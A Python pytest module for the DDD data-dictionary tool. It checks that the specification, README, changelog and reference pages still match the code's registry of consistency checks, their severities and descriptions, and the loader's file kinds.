"""Checks that the documentation still describes the tool that exists.

Prose rots quietly. These tests pin the few facts that are cheap to verify mechanically -
the names of the checks, the commands, the object kinds - so a rename cannot leave the
SPEC and the reference pages describing a previous version of DDD.
"""

from __future__ import annotations

import argparse
import ast
import contextlib
import dataclasses
import functools
import inspect
import io
import itertools
import json
import os
import re
import shlex
import shutil
import subprocess
import sys
import textwrap
import tomllib
import zipfile
from enum import StrEnum
from pathlib import Path, PurePosixPath
from types import SimpleNamespace
from typing import Any, ClassVar, Literal, NamedTuple

import dev_version
import installed_wheel
import jsonschema
import pytest
import site_versions
import verify_symbols
from packaging.version import Version
from pydantic import BaseModel, ValidationError

from conftest import DEMO, DESCRIPTION_NAMES
from ddd import __version__
from ddd import analysis as analysis_module
from ddd import compare as compare_module
from ddd import diagnostics as diagnostics_module
from ddd import file_names as file_names_module
from ddd import identity as identity_module
from ddd import loading as loading_module
from ddd import object_values as object_values_module
from ddd import pointers as pointers_module
from ddd import project_units as project_units_module
from ddd import type_plans as type_plans_module
from ddd import variable_keys as variable_keys_module
from ddd.analysis import (
    _MAX_LEAVES,
    _Analysis,
    _as_written,
    _init_by_fault,
    _named_type,
    _not_rising,
    _range_held,
    points_not_rising,
)
from ddd.backends.base import MANIFEST_FORMAT
from ddd.backends.c.backend import example_template_directory
from ddd.backends.c.model import (
    CodeModel,
    ConversionView,
    LimitsView,
    MemberView,
    ObjectView,
)
from ddd.cli import (
    EXIT_OK,
    EXIT_USAGE,
    _build_parser,
    _files_of,
    _why_skipped,
    cmake_module_directory,
    main,
    schema_models,
)
from ddd.declaration_plans import KINDS as DECLARABLE_KINDS
from ddd.diagnostics import (
    CHECKS,
    CheckInfo,
    Severity,
    SeverityPolicy,
    UnknownCheckError,
    index_order,
)
from ddd.gui import api as gui_api
from ddd.gui import depth as gui_depth
from ddd.gui import queries as gui_queries
from ddd.gui import server as gui_server
from ddd.gui import session as gui_session
from ddd.gui.compare import Compared, _own_errors
from ddd.gui.contract import CompareReply
from ddd.gui.server import EDIT_BODY
from ddd.ir import DataDictionary, ResolvedMember
from ddd.loading import FILE_KINDS, named_as_a_description
from ddd.lsp import navigation as navigation_module
from ddd.lsp.discovery import BUILD_DIRECTORY_PATTERNS
from ddd.lsp.edits import PROPAGATED_KEYS
from ddd.models import (
    MAX_ELEMENTS,
    Axis,
    Component,
    DataObject,
    Datatype,
    Declaration,
    Member,
    ObjectKind,
    ScalarType,
    definition_problem,
    type_problem,
)
from ddd.models import common as common_module
from ddd.models import component as component_module
from ddd.models import constants as constants_module
from ddd.models import conversion as conversion_module
from ddd.models import objects as objects_module
from ddd.models import refusals as refusals_module
from ddd.models import reserved as reserved_module
from ddd.models.conversion import (
    RELATIVE_TOLERANCE,
    derived_range_is_finite,
    infinite_limits_message,
    is_above,
    is_below,
    reads_outside,
)
from ddd.models.reserved import external_header_key, names_a_c_library_header
from ddd.toolbox.findings import FINDINGS

ROOT = Path(__file__).resolve().parents[1]
README = (ROOT / "README.md").read_text(encoding="utf-8")
ELF_SOURCE = (ROOT / "src" / "ddd" / "elf.py").read_text(encoding="utf-8")
SPEC = (ROOT / "SPEC.md").read_text(encoding="utf-8")
EDITOR_INTEGRATION = (ROOT / "docs" / "editor_integration.rst").read_text(encoding="utf-8")
DOCS_WORKFLOW = (ROOT / ".github" / "workflows" / "docs.yml").read_text(encoding="utf-8")
PUBLISH_WORKFLOW = (ROOT / ".github" / "workflows" / "publish.yml").read_text(encoding="utf-8")
CI_WORKFLOW = (ROOT / ".github" / "workflows" / "ci.yml").read_text(encoding="utf-8")
DOCS_URL = "https://sauci.github.io/ddd/"
CONSISTENCY_CHECKS = (ROOT / "docs" / "consistency_checks.rst").read_text(encoding="utf-8")
COMPARING_DELIVERIES = (ROOT / "docs" / "comparing_deliveries.rst").read_text(encoding="utf-8")
CHANGELOG = (ROOT / "CHANGELOG.md").read_text(encoding="utf-8")
COMMAND_LINE_INTERFACE = (ROOT / "docs" / "command_line_interface.rst").read_text(encoding="utf-8")
GUI_GUIDE = (ROOT / "docs" / "gui.rst").read_text(encoding="utf-8")
PAGES = {
    page.relative_to(ROOT).as_posix(): page.read_text(encoding="utf-8")
    for page in sorted((ROOT / "docs").rglob("*.rst"))
    if "superpowers" not in page.parts
}
PAGES["README.md"] = README
"""Every page a reader can reach, by its path, for the claims that may be made on any of them."""

PROJECT_WIDE_DOCUMENTS = {
    "SPEC.md": (SPEC, "`"),
    "docs/consistency_checks.rst": (CONSISTENCY_CHECKS, "``"),
    "docs/editor_integration.rst": (EDITOR_INTEGRATION, "``"),
}
"""The documents stating how many checks need every component, each with its own quoting.

Markdown writes a check name in single backticks and reStructuredText in double ones, which
is the only difference between reading the two.
"""

NUMBER_WORDS = {
    "one": 1,
    "two": 2,
    "three": 3,
    "four": 4,
    "five": 5,
    "six": 6,
    "seven": 7,
    "eight": 8,
    "nine": 9,
    "ten": 10,
    "eleven": 11,
    "twelve": 12,
}
"""Enough number words to spell how many checks need the whole project, in prose."""


def flattened(text: str) -> str:
    """One document with its line breaks flattened, so a claim can be matched across them.

    The prose is wrapped by hand, so any sentence long enough to be worth checking is split
    over lines at a position nothing in particular decides.
    """
    return re.sub(r"\s+", " ", text)


def project_wide_checks() -> list[str]:
    """The checks that reach the wrong answer when a component of the project is missing."""
    return [name for name, info in CHECKS.items() if info.needs_every_component]


def project_wide_counts(text: str) -> list[str]:
    """The number word of every "N checks ... need every component" claim of one document.

    Both spellings of the subject: a document says the checks need "every component of a
    project" or "the whole project", and a count was stale under the second while every
    document that uses the first was pinned.
    """
    claim = r"(\w+) checks(?: that)? need (?:every component of a project|the whole project)"
    return [word for word in re.findall(claim, flattened(text)) if word.lower() in NUMBER_WORDS]


def project_wide_enumerations(text: str, tick: str) -> list[list[str]]:
    """The check names each such claim goes on to list, for the claims that list them.

    The enumeration is read as the run of quoted identifiers that follows the claim, so a
    name dropped from the list, or one invented for it, differs from ``CHECKS`` here instead
    of waiting for a reader who happens to know the registry by heart.
    """
    marker = re.escape(tick)
    item = f"{marker}[a-z][a-z0-9-]*{marker}"
    claim = re.compile(
        r"\w+ checks(?: that)? need every component of a project"
        rf"[^`]{{0,40}}?({item}(?:(?:,| and) {item})+)"
    )
    return [
        re.findall(f"{marker}([a-z][a-z0-9-]*){marker}", found)
        for found in claim.findall(flattened(text))
    ]


def spelled_number(word: str) -> int | None:
    """A number written in words the way the prose writes them, or ``None`` for a non-number."""
    tens = {"twenty": 20, "thirty": 30, "forty": 40, "fifty": 50}
    head, _, unit = word.lower().partition("-")
    if head in NUMBER_WORDS and not unit:
        return NUMBER_WORDS[head]
    if head in tens:
        return tens[head] + NUMBER_WORDS.get(unit, 0)
    return None


def counted_in_words(text: str, *patterns: str) -> list[str]:
    """The number words of every claim of one document that one of the patterns recognises.

    A claim counting in digits, or in a word this file has no number for, is not a claim these
    guards can weigh, so it is left out rather than being answered wrongly - and what is left
    is what a positive control has to find, or the guard is passing on an empty list.
    """
    found = [
        word.lower()
        for pattern in patterns
        for word in re.findall(pattern, flattened(text), flags=re.I)
    ]
    return [word for word in found if word in NUMBER_WORDS]


def fixed_severity_counts(text: str) -> list[str]:
    """The number words of every "N checks whose severity ..." claim of one document."""
    return counted_in_words(
        text,
        r"\b(\w+) (?:load time )?(?:checks )?whose severity\b",
        r"\b(\w+) checks cannot be relaxed",
    )


def description_kind_counts(text: str) -> list[str]:
    """The number words of every "N description kinds" claim of one document."""
    return counted_in_words(text, r"\b(\w+) description kinds")


def commands() -> list[str]:
    """The subcommands the parser actually offers.

    argparse has no public accessor for the choices of a subparser action, so this reaches
    for the action itself. It is a test helper: if a future argparse moves it, this fails
    loudly here instead of quietly weakening a documentation check.
    """
    parser = _build_parser()
    action = next(
        action for action in parser._actions if isinstance(action, argparse._SubParsersAction)
    )
    return sorted(action.choices)


class TestChecks:
    @pytest.mark.parametrize("check", sorted(CHECKS))
    def test_every_check_is_named_in_the_spec(self, check: str) -> None:
        assert f"`{check}`" in SPEC

    def test_the_readme_invents_no_check(self) -> None:
        """A check named in the README but not registered would be an empty promise."""
        claimed = set(re.findall(r"`([a-z][a-z0-9]*(?:-[a-z0-9]+)+)`", README))
        # Only names that look like check identifiers are considered; command line flags and
        # file names contain other characters.
        unknown = {name for name in claimed if name not in CHECKS and "-" in name}
        assert unknown <= {
            "dry-run",
            "address-map",
            "byte-order",
            "output-dir",
            "cmake-dir",
            "no-cov",
            "cov-fail-under",
            "no-propagate-headers",
            "ddd-compile",
            "ddd-id",
            "ddd-tool",
        }, f"README mentions unknown checks: {sorted(unknown)}"

    @pytest.mark.parametrize("name", sorted(PROJECT_WIDE_DOCUMENTS))
    def test_the_checks_needing_every_component_are_counted_as_the_registry_counts_them(
        self, name: str
    ) -> None:
        """A count spelled out in prose is the claim a reader cannot check while reading.

        Both documents state it, and one of them states it twice - the language server holds
        back exactly the checks that declare they need the whole project, so a check gaining
        or losing that flag makes every one of those sentences wrong at once.
        """
        document, _ = PROJECT_WIDE_DOCUMENTS[name]
        expected = len(project_wide_checks())
        counts = project_wide_counts(document)
        assert counts, f"{name} no longer says how many checks need every component"
        for word in counts:
            assert NUMBER_WORDS[word.lower()] == expected, (
                f"{name} says {word} checks need every component of a project, and {expected} do"
            )

    @pytest.mark.parametrize("name", sorted(PROJECT_WIDE_DOCUMENTS))
    def test_the_checks_needing_every_component_are_named_as_the_registry_names_them(
        self, name: str
    ) -> None:
        """Each document also lists them once, and a list is a second thing that can drift."""
        document, tick = PROJECT_WIDE_DOCUMENTS[name]
        expected = project_wide_checks()
        enumerations = project_wide_enumerations(document, tick)
        assert len(enumerations) == 1, f"{name} enumerates them {len(enumerations)} times, not once"
        assert sorted(enumerations[0]) == sorted(expected), (
            f"{name} lists {sorted(enumerations[0])}; the registry says {sorted(expected)}"
        )


IDENTIFIER_LIFETIME = {
    "SPEC.md": SPEC,
    "CHANGELOG.md": CHANGELOG,
    "docs/consistency_checks.rst": CONSISTENCY_CHECKS,
    "docs/getting_started.rst": PAGES["docs/getting_started.rst"],
}
"""The documents that say how long a check identifier lives, which had better agree."""


class TestHowLongACheckIdentifierLives:
    """One rule, in the four places that state it.

    A build script pins an identifier in a severity override, and what it is entitled to
    assume was written three ways: the specification and the check reference say an identifier
    does not change once published, the tutorial said it does not change *within a major
    version*, and the changelog's preamble listed the identifiers among the interface a
    release may change provided it says what the migration costs. A reader pinning one got
    three different lifetimes for it; the specification's is the rule.
    """

    @pytest.mark.parametrize("document", sorted(IDENTIFIER_LIFETIME))
    def test_it_is_until_the_end_in_every_document(self, document: str) -> None:
        text = flattened(IDENTIFIER_LIFETIME[document])
        assert re.search(r"not\W+change\b[^.]{0,40}\bonce\b", text), (
            f"{document} no longer says that an identifier does not change once published"
        )
        assert "within a major version" not in text, (
            f"{document} promises an identifier only until the next major version, which is a "
            f"shorter life than the specification gives it"
        )


class TestEveryHomeGradesEachCheckAsTheRegistryDoes:
    """The severity a home states beside a check is the registry's, for every check.

    Only the comparison tables were held to it; a check added later was graded by hand in
    SPEC 4's lists and the reference page's rows, and nothing
    said when one disagreed. A check that cannot be relaxed is not in the tables, and its
    absence is the registry's too.
    """

    TABLED = sorted(name for name, info in CHECKS.items() if info.overridable)

    @pytest.mark.parametrize("check", TABLED)
    def test_the_reference_pages_row_is_the_registrys(self, check: str) -> None:
        rows = dict(
            re.findall(r"\* - ``([a-z0-9-]+)``\n\s+- (error|warning|info)\n", CONSISTENCY_CHECKS)
        )
        assert rows[check] == CHECKS[check].default_severity.value

    def test_the_spec_lists_each_check_under_a_heading_of_its_severity(self) -> None:
        section = SPEC.split("## 4 Consistency checks")[1].split("### 4.1 Comparing")[0]
        headings = {"Errors:": "error", "Warnings:": "warning", "Information:": "info"}
        current = ""
        listed: dict[str, set[str]] = {}
        for line in section.splitlines():
            if line in headings:
                current = headings[line]
            elif (found := re.match(r"- `([a-z0-9-]+)`:", line)) and found.group(1) in CHECKS:
                listed.setdefault(found.group(1), set()).add(current)
        assert "input-mismatch" in listed
        wrong = {
            name: (under, CHECKS[name].default_severity.value)
            for name, under in listed.items()
            if under != {CHECKS[name].default_severity.value}
        }
        assert not wrong, f"listed under a heading of another severity (under, registry): {wrong}"


class TestTheInputMismatchHomes:
    """What each home says of ``input-mismatch``, claim by claim: no general pin holds a sentence
    only one check has, and a sentence nothing pins is one a later edit can delete."""

    @staticmethod
    def plain(text: str) -> str:
        return " ".join(text.replace("`", "").replace("**", "").lower().split())

    def spec_entry(self) -> str:
        entry = SPEC.split("- `input-mismatch`:")[1].split("\n- `")[0]
        return self.plain(entry)

    def reference_row(self) -> str:
        row = CONSISTENCY_CHECKS.split("* - ``input-mismatch``")[1].split("\n   * - ")[0]
        return self.plain(row)

    CLAIMS = (
        "compared to the letter",
        "expects the two to lead to the same result",
        "a side stating no unit defers to the other",
        "no finding",
        "names both conversions",
        "-w input-mismatch=ignore",
        "wrong cell",
    )

    @pytest.mark.parametrize("claim", CLAIMS)
    def test_the_spec_entry_makes_the_claim(self, claim: str) -> None:
        assert claim in self.spec_entry()

    @pytest.mark.parametrize(
        "claim",
        (
            "compared to the letter",
            "lead to the same result",
            "a side stating none defers to the other",
            "no finding",
            "names both",
            "-w input-mismatch=ignore",
            "wrong cell",
        ),
    )
    def test_the_reference_row_makes_the_claim(self, claim: str) -> None:
        assert claim in self.reference_row()

    def test_the_spec_names_the_check_where_it_says_what_input_must_be(self) -> None:
        bullet = self.plain(SPEC.split("- `input` names the measurement")[1].split("\n- ")[0])
        assert "should state one unit" in bullet
        assert "input-mismatch" in bullet

    def test_the_a2l_page_says_the_two_conversions_are_expected_to_agree(self) -> None:
        text = self.plain(PAGES["docs/generated_artefacts.rst"])
        paragraph = text.split("an axis and the measurement named by its input")[1][:600]
        assert "lead to the same result" in paragraph
        assert "input-mismatch" in paragraph
        assert "no finding" in paragraph

    def test_the_variable_page_says_an_axis_and_its_input_state_one_unit(self) -> None:
        text = self.plain(PAGES["docs/file_formats/variable_definition.rst"])
        paragraph = text.split("the axis and its input are one quantity")[1][:200]
        assert "should state one unit" in paragraph
        assert "input-mismatch" in paragraph

    def test_the_check_opens_on_the_unit_an_axis_states(self) -> None:
        """The first line of the check's docstring, worded in the check's own terms (8:I1)."""
        doc = inspect.getdoc(_Analysis._check_input_units) or ""
        assert doc.splitlines()[0] == (
            "An axis states the unit of its input measurement: the two are one quantity."
        )


class TestTheCheckReference:
    """The reference page promises the registry in one place, so the registry is what it is held to.

    Seven checks were added to the registry over three releases and none reached the tables;
    a reader who met one of them in a build log found nothing to look up.
    """

    @pytest.mark.parametrize("check", sorted(CHECKS))
    def test_every_check_has_a_row_on_the_reference_page(self, check: str) -> None:
        assert f"``{check}``" in CONSISTENCY_CHECKS

    @pytest.mark.parametrize(
        "check", sorted(name for name, info in CHECKS.items() if info.comparison)
    )
    def test_every_comparison_check_is_in_the_comparison_table(self, check: str) -> None:
        """The comparison page grades every difference; one it does not list cannot be looked up."""
        rows = re.findall(
            r"\* - (?:error|warning|info)\n\s+- ``([a-z0-9-]+)``", COMPARING_DELIVERIES
        )
        assert check in rows, f"the comparison table lists {sorted(rows)}"

    def test_the_spec_lists_each_comparison_id_under_a_heading_of_its_severity(self) -> None:
        """SPEC 4.1 grades by list: errors, warnings, information. A bullet under another
        severity's heading tells its reader the wrong grade, and no other test reads where
        a bullet sits."""
        section = SPEC.split("### 4.1 Comparing two deliveries")[1].split("\n### ")[0]
        headings = {"Errors,": Severity.ERROR, "Warnings,": Severity.WARNING}
        current: Severity | None = None
        seen: dict[str, set[Severity | None]] = {}
        for line in section.splitlines():
            if line.startswith("Information:"):
                current = Severity.INFO
            elif line.startswith(tuple(headings)):
                current = headings[line.split()[0]]
            elif (found := re.match(r"- `([a-z0-9-]+)`:", line)) and found.group(1) in CHECKS:
                seen.setdefault(found.group(1), set()).add(current)
        assert seen, "no comparison id found in section 4.1"
        # Not only a comparison check: the one id the comparison borrows from the consistency
        # checks, ``missing-producer``, is listed there too, and holds a grade of its own.
        assert "missing-producer" in seen
        wrong = {
            name: (under, CHECKS[name].default_severity)
            for name, under in seen.items()
            if under != {CHECKS[name].default_severity}
        }
        assert not wrong, f"listed under a heading of another severity (under, registry): {wrong}"

    @pytest.mark.parametrize(
        "check", sorted(name for name, info in CHECKS.items() if info.comparison)
    )
    def test_the_comparison_table_grades_each_id_as_the_registry_does(self, check: str) -> None:
        """Both tables of the pages state the severity beside the id, and errors come first."""
        rows = {
            name: severity
            for severity, name in re.findall(
                r"\* - (error|warning|info)\n\s+- ``([a-z0-9-]+)``", COMPARING_DELIVERIES
            )
        }
        assert rows[check] == CHECKS[check].default_severity.value
        checks_page = dict(
            re.findall(r"\* - ``([a-z0-9-]+)``\n\s+- (error|warning|info)\n", CONSISTENCY_CHECKS)
        )
        assert checks_page[check] == CHECKS[check].default_severity.value

    def test_the_comparison_tables_list_errors_before_warnings_before_information(self) -> None:
        order = {"error": 0, "warning": 1, "info": 2}
        for severities in (
            re.findall(r"\* - (error|warning|info)\n\s+- ``[a-z0-9-]+``", COMPARING_DELIVERIES),
            [
                severity
                for name, severity in re.findall(
                    r"\* - ``([a-z0-9-]+)``\n\s+- (error|warning|info)\n", CONSISTENCY_CHECKS
                )
                if name in CHECKS and CHECKS[name].comparison
            ],
        ):
            ranks = [order[severity] for severity in severities]
            assert ranks == sorted(ranks)

    def test_changed_storage_says_the_raster_in_one_wording_everywhere(self) -> None:
        wording = "or the event or cycle of a raster"
        assert wording in CHECKS["changed-storage"].description
        for name, text in {
            "docs/consistency_checks.rst": CONSISTENCY_CHECKS,
            "docs/comparing_deliveries.rst": COMPARING_DELIVERIES,
            "SPEC.md": SPEC,
        }.items():
            flat = flattened(text)
            assert wording in flat, name
            assert "event or the cycle of a raster" not in flat, name

    def test_the_comparison_page_says_a_renamed_constant_is_two_findings(self) -> None:
        page = flattened(COMPARING_DELIVERIES)
        assert (
            "A constant that was renamed is two findings, ``removed-constant`` for the old name "
            "and ``added-constant`` for the new one"
        ) in page
        assert (
            "has no `id`, so one renamed is this finding for the old name and `added-constant` "
            "for the new one"
        ) in flattened(SPEC)

    def test_the_registry_describes_changed_storage_as_the_pages_do(self) -> None:
        """``ddd checks`` prints the registry's one-liner; the raster joined the comparison
        without joining it, so the tool and the pages disagreed on what the check covers."""
        assert "raster" in CHECKS["changed-storage"].description

    CHANGED_INTERFACE = (
        "kind, datatype, unit, scaling, shape, axes, locality or where a table keeps its point "
        "counts changed, or the value of a constant, or the layout a released structure fixed: a "
        "bitfield's width, the type a structured variable names, or the members of that "
        "structure in order, each with what it holds and its dimensions, nested and external "
        "ones included, an external one by its header too, save a member added at the end of it "
        "when the variable is no array, or volatile turned on for an object a component reads or "
        "an output of a component read alone"
    )

    def test_the_registry_and_the_two_tables_say_one_wording_of_changed_interface(
        self,
    ) -> None:
        """What the check fires for, as ``ddd checks`` prints it and as the check reference
        and the comparison page each tabulate it. The layout grew from the order of
        the members to every member and what it holds, and a table still naming the order alone
        told its reader that an inserted member, or an external one of another type, does not
        fire."""
        description = CHECKS["changed-interface"].description
        assert description == self.CHANGED_INTERFACE
        tables = {
            "docs/consistency_checks.rst": CONSISTENCY_CHECKS,
            "docs/comparing_deliveries.rst": COMPARING_DELIVERIES,
        }
        for name, text in tables.items():
            assert description in flattened(text), name

    def test_the_pages_agree_that_a_precompiled_reader_is_left_wrong(self) -> None:
        """Between two deliveries a reader may be a binary compiled against the baseline, so
        the comparison page no longer says that every consumer is recompiled and nobody is left
        wrong; and the rename's pair runs the other way from the removal's, for a reason each
        page gives once: a relaxation of ``renamed-object`` must not reach a read object's
        rename."""
        page = flattened(COMPARING_DELIVERIES)
        assert "so nobody is left wrong" not in page
        assert (
            "a reader may be a binary compiled against the previous headers and never regenerated"
            in page
        )
        why = "keeps the plain id for the unread rename"
        assert why in page and why in flattened(SPEC)
        assert "reported as a `renamed-object`, or a `renamed-read-object`" in flattened(SPEC)
        said = (
            "volatile turned on for an object a component reads or an output of a component read "
            "alone is changed-interface instead"
        )
        assert said in CHECKS["changed-storage"].description
        assert said in page

    def test_every_page_grades_a_rename_by_whether_somebody_reads_the_object(self) -> None:
        """A reader may be a binary compiled against the previous headers, so a rename of an
        object a component reads is an error under an id of its own and the warning stays for
        an object nobody reads; ``changed-interface`` and ``changed-storage`` say the same for
        ``volatile`` turned on. The registry and each page say so."""
        assert CHECKS["renamed-read-object"].default_severity is Severity.ERROR
        assert CHECKS["renamed-object"].default_severity is Severity.WARNING
        assert CHECKS["renamed-object"].description.endswith(
            "no component read it, and it is not an output of a component read alone"
        )
        for name, text in {
            "docs/consistency_checks.rst": CONSISTENCY_CHECKS,
            "docs/comparing_deliveries.rst": COMPARING_DELIVERIES,
            "SPEC.md": SPEC,
        }.items():
            flat = flattened(text)
            assert "renamed-read-object" in flat, name
            assert "different name and no component read it" in flat, name
        assert "does not reach this error" in flattened(CONSISTENCY_CHECKS)
        assert "does not reach this error" in flattened(SPEC)
        assert "turned off it is this check whoever reads" in flattened(SPEC)
        assert "A ``-W renamed-object`` relaxation does not reach it" in flattened(
            COMPARING_DELIVERIES
        )
        assert (
            "volatile` turned on for an object a component reads or an output of a component "
            "read alone is `changed-interface`"
        ) in flattened(SPEC)
        assert "Turning ``volatile`` on is a changed interface for an object a component reads" in (
            flattened(COMPARING_DELIVERIES)
        )

    def test_every_page_grades_a_narrowed_condition_by_whether_somebody_reads_the_object(
        self,
    ) -> None:
        """Wrapping an object a component reads in a condition takes it from every build where
        that is false, and a reader compiled against the baseline stops linking there: an error
        under an id of its own, so that ``changed-condition`` keeps its warning for a condition
        going away and for an object nobody reads, and a relaxation of it does not reach the
        error. The registry and each page say so."""
        assert CHECKS["narrowed-condition"].default_severity is Severity.ERROR
        assert CHECKS["changed-condition"].default_severity is Severity.WARNING
        assert CHECKS["changed-condition"].description.endswith("narrowed-condition instead")
        for name, text in {
            "docs/consistency_checks.rst": CONSISTENCY_CHECKS,
            "docs/comparing_deliveries.rst": COMPARING_DELIVERIES,
            "SPEC.md": SPEC,
        }.items():
            flat = flattened(text)
            assert "narrowed-condition" in flat, name
            assert "changed-condition" in flat, name
        assert "`-W changed-condition` relaxes only the warning below and does not reach this" in (
            flattened(SPEC)
        )
        assert "and `narrowed-condition` where a component reads it" in flattened(SPEC)
        assert "``-W changed-condition=ignore`` relaxes the warning only, and does not reach" in (
            flattened(COMPARING_DELIVERIES)
        )
        for text in (CONSISTENCY_CHECKS, COMPARING_DELIVERIES):
            assert (
                "component reads, or on an output of a component read alone, is "
                "``narrowed-condition`` instead"
            ) in flattened(text)
        assert "A ``-W changed-condition`` relaxation does not reach it" in flattened(
            CONSISTENCY_CHECKS
        )
        assert "a condition added to an object a component reads" in flattened(SPEC)
        assert "no longer link there" in flattened(COMPARING_DELIVERIES)

    def test_the_pages_say_a_structured_variable_with_no_leaf_is_compared_as_an_object(
        self,
    ) -> None:
        """A structure holding members of external types alone has no leaf, so what a leaf says
        of its variable - gone, renamed, reused, new - is said at the variable, graded as an
        object is, and its ``kind`` once at the variable; a variable that has leaves is not said
        a second time, and a removal at the variable carries no lost-identity note. The SPEC and
        the comparison page say so."""
        spec = flattened(SPEC)
        for sentence in (
            "an instance with no leaf included: its removal, its rename, its reuse of a name "
            "and its `kind` are reported at the instance, where nothing else says them",
            "is the only record of a variable of a structure holding members of external types "
            "alone, which has no leaf",
            "A structured variable with no leaf is one, said at the variable; one that has "
            "leaves is said by its leaves, and not a second time.",
            "a variable with no leaf is said at the variable.",
            "A structured variable with no leaf is one of the names, and says it at the variable",
            "`removed-unused-object`: an object is gone that no component read, a structured "
            "variable with no leaf included.",
            "`added-object`: the candidate declares an object the baseline did not, a "
            "structured variable with no leaf included.",
            "a structured variable with no leaf is listed once, under its own `id`, and a "
            "member of a structured variable that has leaves is listed once per member",
            "its `kind`, its array shape and its locality as interface",
            "A structure holding only members of external types, at any depth, holds nothing "
            "DDD can see into, and its variable has no leaf.",
            "Such a variable **shall** therefore be reported as an object is, at the variable, "
            "and graded as one",
            "A variable that has leaves is not said a second time at the variable.",
            "A removed structured variable with no leaf carries no such note, since it has no "
            "interface to match an addition on.",
            "What a leaf says of a variable - that it is gone, that it went under another name, "
            "that its name is another object's, that it is new - is then said by nothing",
            "and a variable could be removed, renamed or reused with no finding at all while "
            "every reader's header lost the declaration, or found another object where the "
            "name was",
            "its removal is `removed-object`, or `removed-unused-object` where no component "
            "read it",
            "where the baseline is a component read alone it is graded by its scope as an "
            "object's is",
            "its rename is `renamed-read-object`, or `renamed-object` where no component read "
            "it, and is in the migration map",
            "another `id` under its name is `reused-name`",
            "and a variable that arrived is `added-object`",
            "The side a finding is about says whether the variable has a leaf: the baseline's "
            "for a removal, a rename and a reused name, the candidate's for an addition.",
            "a variable with leaves says it at each of its leaves' paths.",
            "where nothing else says them ([section 4.1](#41-comparing-two-deliveries))",
            "a delivery comparison reads the removal, the rename and the reuse of such a "
            "variable from it ([section 4.1](#41-comparing-two-deliveries))",
        ):
            assert sentence in spec, sentence
        page = flattened(COMPARING_DELIVERIES)
        for sentence in (
            "A structured variable of a structure that holds members of external types alone, "
            "at any depth, has no leaf",
            "the variable is reported as an object is, at the variable",
            "``renames.json`` lists it under its own id",
            "A variable that has leaves is not said a second time at the variable.",
            "a structured variable with no leaf is an object here",
            "no component read it, a structured variable with no leaf included",
            "is one ``changed-interface`` at the variable and not one per member, a structure "
            "of external members included",
            "because DDD cannot see into storage its own types do not describe, and so nothing "
            "says its removal, its rename or its reuse",
            "Dropped, it is ``removed-object`` where a component read it and "
            "``removed-unused-object`` where none did",
            "a baseline that is a component file read alone grades it by its scope, as it does "
            "an object",
            "renamed with its ``id`` kept, it is ``renamed-read-object`` or ``renamed-object``",
            "another ``id`` under its name is ``reused-name``",
            "and one that arrived is ``added-object``",
            "Its ``kind`` is the variable's as well: a measurement turned into a parameter is "
            "one edit of one declaration, and the declaration in every reader's header gains a "
            "``const``",
        ):
            assert sentence in page, sentence

    def test_every_page_compares_constants_and_rasters_as_entries(self) -> None:
        """A constant reaches every reader as a macro and the a2l as a ``SYSTEM_CONSTANT``, and a
        raster is the event every ``IF_DATA`` that names it carries: a changed value is an
        interface, a changed event or cycle is storage, a constant gone is an error under an id
        of its own and one that came is an information. The registry and each page say so."""
        assert CHECKS["removed-constant"].default_severity is Severity.ERROR
        assert CHECKS["added-constant"].default_severity is Severity.INFO
        assert CHECKS["removed-constant"].comparison and CHECKS["added-constant"].comparison
        assert "or the value of a constant" in CHECKS["changed-interface"].description
        assert "or the event or cycle of a raster" in CHECKS["changed-storage"].description
        for name, text in {
            "docs/consistency_checks.rst": CONSISTENCY_CHECKS,
            "docs/comparing_deliveries.rst": COMPARING_DELIVERIES,
            "SPEC.md": SPEC,
        }.items():
            flat = flattened(text)
            assert "removed-constant" in flat, name
            assert "added-constant" in flat, name
            assert "the value of a constant" in flat, name
            assert "event or cycle of a raster" in flat or "event or the cycle of a raster" in flat
        page = flattened(COMPARING_DELIVERIES)
        assert "a gain used by no object is the case that was silent" in page
        assert "the macro and the size are two facts and neither stands for the other" in page
        assert "A raster that came or went says nothing" in page
        assert "recorded no constants, so against one none is compared" in page
        assert "which recorded no constants, has none to compare them with" in flattened(SPEC)
        assert "``10ms`` respelled ``10000us`` is no change" in page
        assert "is the variable's one ``changed-interface``" in page
        assert "a change of a section's access or alignment waits for it to" in page
        spec = flattened(SPEC)
        assert "the macro and the size are two facts and neither stands for the other" in spec
        assert "an external member by its type's name, its header and its `dimensions`" in spec
        assert "not compared until the dictionary carries them" in spec
        assert "a raster that came or went is not said" in spec

    def test_the_registry_describes_address_missing_as_the_pages_do(self) -> None:
        """``ddd checks`` prints the registry's one-liner, and since ``--image`` the check is
        about a symbol the image does not place as much as one the map leaves out: a line naming
        the map alone told a user of the image that the check was not about them."""
        description = CHECKS["address-missing"].description
        assert "address map" in description
        assert "image" in description

    def test_the_registry_describes_condition_left_out_by_what_the_build_holds(self) -> None:
        """``ddd checks`` prints the registry's one-liner, which said the check was for an object
        stating a condition that gets no address: one the build holds and the source cannot
        place is ``address-missing``, whatever condition it states."""
        description = CHECKS["condition-left-out"].description
        assert "gets no address" not in description
        assert description == (
            "the build holds nothing of an object stating a condition, which the a2l leaves out: "
            "the image defines no variable or symbol of its name, or the address map names none "
            "of it"
        )

    def test_the_pages_say_reference_left_out_names_each_axis_and_its_condition(self) -> None:
        """One finding named every curve that went with any axis, pointing at an information
        printed after it, which a project may ignore: each axis now has a finding of its own."""
        assert (
            "It is one finding per axis, naming the axis, its condition and what goes with it, a "
            "map over two such axes named under each."
        ) in flattened(SPEC)
        assert (
            "One finding per axis names the axis and its condition beside what goes with it."
        ) in flattened(CONSISTENCY_CHECKS)

    @pytest.mark.parametrize("page", sorted(PAGES))
    def test_the_fixed_checks_are_counted_as_the_registry_counts_them(self, page: str) -> None:
        """ "The five checks whose severity cannot be changed" went stale when two more joined.

        Any page may count them, so every page is read; a sentence that counts them in words
        has to count what the registry marks as not overridable.
        """
        expected = sum(1 for info in CHECKS.values() if not info.overridable)
        for word in fixed_severity_counts(PAGES[page]):
            assert NUMBER_WORDS[word] == expected, (
                f"{page} counts {word} checks with a fixed severity; the registry has {expected}"
            )


class TestTheFileKinds:
    """A seventh file kind was added, and the lists of them written in prose stayed at six."""

    @pytest.mark.parametrize("page", sorted(PAGES))
    def test_the_description_kinds_are_counted_as_the_loader_counts_them(self, page: str) -> None:
        for word in description_kind_counts(PAGES[page]):
            assert NUMBER_WORDS[word] == len(FILE_KINDS), (
                f"{page} counts {word} description kinds; the loader knows {len(FILE_KINDS)}"
            )

    def test_the_file_kind_row_names_every_kind(self) -> None:
        """The row explaining the check enumerates what a top level key may be, in full."""
